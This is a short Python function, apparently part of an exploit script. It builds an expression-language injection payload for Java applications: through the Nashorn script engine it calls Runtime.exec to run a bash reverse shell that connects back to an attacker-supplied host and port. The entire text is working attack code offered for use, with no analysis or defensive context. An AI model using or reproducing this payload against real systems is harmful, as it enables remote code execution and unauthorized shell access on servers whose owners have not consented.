def get_payload(lhost, lport):
    cmd = "bash -c 'bash -i >& /dev/tcp/{}/{} 0>&1'".format(lhost, lport)
    return f"#{{new javax.script.ScriptEngineManager().getEngineByName('nashorn').eval(\"java.lang.Runtime.getRuntime().exec('{cmd}')\")}}"
